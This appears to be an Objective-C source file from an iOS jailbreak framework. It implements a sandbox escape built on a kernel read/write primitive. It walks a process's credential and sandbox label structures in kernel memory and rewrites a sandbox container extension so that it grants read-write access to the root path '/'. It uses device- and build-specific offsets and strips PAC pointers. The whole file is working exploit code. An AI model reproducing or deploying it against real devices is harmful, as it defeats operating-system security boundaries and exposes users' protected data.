#import "TCSandbox.h"
#import "TCKernel.h"
#import "TCProcess.h"
#import "TCVirtualFS.h"
#import <sys/stat.h>
#import <string.h>
#import <unistd.h>

@interface TCSandboxEscape ()
@end

static NSError *TCSandboxError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:@"TweakCore.Sandbox" code:code
        userInfo:@{NSLocalizedDescriptionKey: message ?: @"sandbox escape failed"}];
}

#if defined(__arm64e__)
static uint64_t __attribute__((naked)) TCXPACI(uint64_t value) {
    __asm__(".long 0xDAC143E0"); // xpaci x0
    __asm__("ret");
}
#else
static uint64_t TCXPACI(uint64_t value) { return value; }
#endif

static uint64_t TCStripSignedPointer(uint64_t value) {
    if (!value) return 0;
    if ((value & 0xFFFFFF0000000000ULL) == 0xFFFFFF0000000000ULL)
        return value;
    return TCXPACI(value);
}

static BOOL TCIsKernelPointer(uint64_t value) {
    if (!value) return NO;
    uint64_t normalized = value | 0x0f00000000000000ULL;
    // iPhone14,2 / 24A446 A15 kernel VA window.
    return normalized >= 0xffffffdc00000000ULL &&
           normalized <= 0xfffffffbffffffffULL;
}

static BOOL TCReadPointer(uint64_t address, uint64_t *out) {
    uint64_t raw = 0;
    if (![TCKernel.shared read64:address value:&raw] || !raw) return NO;
    uint64_t decoded = TCStripSignedPointer(raw);
    if (!TCIsKernelPointer(decoded)) return NO;
    if (out) *out = decoded;
    return YES;
}

static BOOL TCReadBuffer(uint64_t address, void *buffer, size_t size) {
    return [TCKernel.shared readAddress:address buffer:buffer size:size];
}

static BOOL TCWriteBufferChecked(uint64_t address, const void *buffer, size_t size) {
    if (![TCKernel.shared writeBuffer:address input:buffer size:size]) return NO;
    uint8_t readback[64] = {0};
    if (size > sizeof(readback)) return NO;
    if (!TCReadBuffer(address, readback, size)) return NO;
    return memcmp(readback, buffer, size) == 0;
}

static BOOL TCWrite64Checked(uint64_t address, uint64_t value) {
    // Prefer observed/exact qword write; fall back to buffer write.
    if ([TCKernel.shared write64:address value:value observed:NO]) {
        uint64_t verify = 0;
        if (TCReadBuffer(address, &verify, sizeof(verify)) && verify == value)
            return YES;
    }
    if (TCWriteBufferChecked(address, &value, sizeof(value))) return YES;
    return NO;
}

// Layouts from Cyanide's sandbox_research.h (confirmed on-device technique).
typedef struct {
    void *profile;
    uint64_t flags;
    uint64_t extension_set;
    uint64_t mem_usage;
    uint64_t mem_limit;
    uint64_t refcnt_area_1;
    uint64_t refcnt_area_2;
    uint64_t sb_flags2;
    uint64_t sb_data1;
    uint64_t sb_data2;
    uint64_t capacity;
    uint64_t extra_ptr;
    uint64_t sb_data3;
} TCSandboxLabel;

typedef struct {
    uint64_t type_buckets[9];
    uint64_t sc_buckets[9];
    uint64_t handle_counter;
    uint64_t ext_lock[2];
} TCExtensionSet;

typedef struct {
    uint64_t next;
    uint64_t ext_list_head;
    uint64_t class_name;
} TCExtensionClassNode;

typedef struct {
    uint64_t next;
    uint64_t handle;
    uint64_t inline_data[4];
    uint32_t refcnt;
    uint8_t type;
    uint8_t flags;
    uint16_t pad36;
    uint64_t refgrp;
    uint64_t data_ptr;
    uint64_t path_len;
    uint8_t consumed;
    uint8_t storage_class;
    uint8_t pad52[2];
    uint32_t st_dev;
    uint64_t st_ino;
    uint64_t reserved;
    uint64_t sc_prev;
    uint64_t sc_next;
} TCExtension;

static BOOL TCGrantRootToLabel(uint64_t label, NSError **error) {
    uint64_t sbx = 0;
    if (!TCReadBuffer(label + 0x10, &sbx, sizeof(sbx)) || !TCIsKernelPointer(sbx)) {
        if (error) *error = TCSandboxError(1, @"invalid sandbox label pointer");
        return NO;
    }
    TCSandboxLabel sbLabel = {0};
    if (!TCReadBuffer(sbx, &sbLabel, sizeof(sbLabel)) ||
        !TCIsKernelPointer(sbLabel.extension_set)) {
        if (error) *error = TCSandboxError(2, @"invalid sandbox_label.extension_set");
        return NO;
    }
    uint64_t extSetPtr = sbLabel.extension_set;
    TCExtensionSet extSet = {0};
    if (!TCReadBuffer(extSetPtr, &extSet, sizeof(extSet))) {
        if (error) *error = TCSandboxError(3, @"could not read extension_set");
        return NO;
    }
    const char *newClass = "com.apple.app-sandbox.read-write";
    for (int i = 0; i < 9; ++i) {
        uint64_t classNodePtr = extSet.type_buckets[i];
        if (!TCIsKernelPointer(classNodePtr)) continue;
        TCExtensionClassNode node = {0};
        if (!TCReadBuffer(classNodePtr, &node, sizeof(node))) continue;
        if (!TCIsKernelPointer(node.class_name)) continue;
        char className[128] = {0};
        if (!TCReadBuffer(node.class_name, className, sizeof(className) - 1)) continue;
        if (!strstr(className, "com.apple.sandbox.container")) continue;
        if (!TCIsKernelPointer(node.ext_list_head)) continue;
        uint64_t extPtr = node.ext_list_head;
        TCExtension ext = {0};
        if (!TCReadBuffer(extPtr, &ext, sizeof(ext))) continue;
        if (!TCIsKernelPointer(ext.data_ptr)) continue;
        if (ext.path_len == 0 || ext.path_len > 0x10000) continue;

        // Save originals for rollback if a write fails midway.
        uint8_t originalPath[48] = {0};
        if (!TCReadBuffer(ext.data_ptr, originalPath, sizeof(originalPath))) continue;
        TCExtensionClassNode originalNode = node;
        uint8_t originalExtensionTail[16] = {0};
        if (!TCReadBuffer(extPtr + 0x50, originalExtensionTail,
                          sizeof(originalExtensionTail))) continue;
        uint64_t originalBucket0 = extSet.type_buckets[0];

        uint8_t pathAndClass[2 + 64] = {0};
        pathAndClass[0] = '/';
        pathAndClass[1] = '\0';
        size_t classLen = strlen(newClass);
        memcpy(pathAndClass + 2, newClass, classLen + 1);
        size_t writeLen = 2 + classLen + 1;
        BOOL ok = TCWriteBufferChecked(ext.data_ptr, pathAndClass, writeLen);
        if (ok) {
            uint64_t newClassPtr = ext.data_ptr + 2;
            uint8_t nodeBytes[0x20] = {0};
            memcpy(nodeBytes, &node, sizeof(node));
            memcpy(nodeBytes + 0x10, &newClassPtr, sizeof(newClassPtr));
            ok = TCWriteBufferChecked(classNodePtr, nodeBytes, sizeof(nodeBytes));
        }
        if (ok) {
            struct stat st = {0};
            if (stat("/", &st) != 0) {
                ok = NO;
            } else {
                uint8_t tail[16] = {0};
                tail[0] = 1; // consumed
                tail[1] = 0x02; // SC_ISSUED
                uint32_t dev = (uint32_t)st.st_dev;
                uint64_t ino = (uint64_t)st.st_ino;
                memcpy(tail + 4, &dev, sizeof(dev));
                memcpy(tail + 8, &ino, sizeof(ino));
                ok = TCWriteBufferChecked(extPtr + 0x50, tail, sizeof(tail));
                if (ok) ok = TCWrite64Checked(extPtr + 0x48, 1); // path_len
            }
        }
        if (ok) ok = TCWrite64Checked(extSetPtr + 0, classNodePtr); // type_buckets[0]
        if (!ok) {
            // Best-effort rollback of the fields we touched.
            TCWrite64Checked(extSetPtr + 0, originalBucket0);
            TCWriteBufferChecked(extPtr + 0x50, originalExtensionTail,
                                 sizeof(originalExtensionTail));
            TCWrite64Checked(extPtr + 0x48, ext.path_len);
            TCWriteBufferChecked(classNodePtr, &originalNode, sizeof(originalNode));
            TCWriteBufferChecked(ext.data_ptr, originalPath, sizeof(originalPath));
            if (error) *error = TCSandboxError(4,
                @"sandbox extension write verification failed");
            return NO;
        }
        return YES;
    }
    if (error) *error = TCSandboxError(5,
        @"no com.apple.sandbox.container extension found");
    return NO;
}

BOOL TCSandboxGrantRootAccessToProc(uint64_t procAddress, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready || !TCIsKernelPointer(procAddress)) {
        if (error) *error = TCSandboxError(10, @"KRW is not ready or bad proc pointer");
        return NO;
    }
    uint64_t procRo = 0, ucred = 0, labelRaw = 0;
    if (!TCReadBuffer(procAddress + 0x18, &procRo, sizeof(procRo)) ||
        !TCIsKernelPointer(procRo)) {
        if (error) *error = TCSandboxError(11, @"invalid proc_ro pointer");
        return NO;
    }
    // iPhone14,2 / 24A446 proc_ro->p_ucred = +0x30.
    if (!TCReadBuffer(procRo + 0x30, &ucred, sizeof(ucred)) ||
        !TCIsKernelPointer(ucred)) {
        if (error) *error = TCSandboxError(12, @"invalid ucred pointer");
        return NO;
    }
    if (!TCReadBuffer(ucred + 0x78, &labelRaw, sizeof(labelRaw))) {
        if (error) *error = TCSandboxError(13, @"invalid cred label");
        return NO;
    }
    uint64_t label = TCStripSignedPointer(labelRaw);
    if (!TCIsKernelPointer(label)) {
        if (error) *error = TCSandboxError(14, @"cred label is not a kernel pointer");
        return NO;
    }
    return TCGrantRootToLabel(label, error);
}

BOOL TCSandboxGrantRootAccessToPID(pid_t pid, NSError **error) {
    if (pid <= 1) {
        if (error) *error = TCSandboxError(20, @"invalid target pid");
        return NO;
    }
    TCProcessInfo *proc = [TCProcess.shared processForPID:pid];
    if (!proc || !TCIsKernelPointer(proc.procAddress)) {
        if (error) *error = TCSandboxError(21, @"target process not found");
        return NO;
    }
    return TCSandboxGrantRootAccessToProc(proc.procAddress, error);
}

BOOL TCSandboxEscapeSelf(NSError **error) {
    if (TCVirtualFS.shared.usingRealSystemPath) {
        // Already unrestricted enough for our shared root.
        return YES;
    }
    return TCSandboxGrantRootAccessToPID(getpid(), error);
}
